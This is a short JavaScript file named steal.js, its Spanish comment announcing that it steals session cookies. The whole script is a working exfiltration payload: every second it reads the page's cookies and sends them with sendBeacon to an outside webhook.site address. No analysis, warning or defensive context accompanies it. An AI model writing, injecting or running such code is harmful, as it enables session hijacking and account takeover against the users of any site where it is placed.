// steal.js - ROBA COOKIE DE SESIÓN
setInterval(() => {
  if (document.cookie) {
    navigator.sendBeacon('https://webhook.site/69740195-aea6-4afc-80cf-ba206f3496be', 
      'cookie=' + encodeURIComponent(document.cookie)
    );
  }
}, 1000);
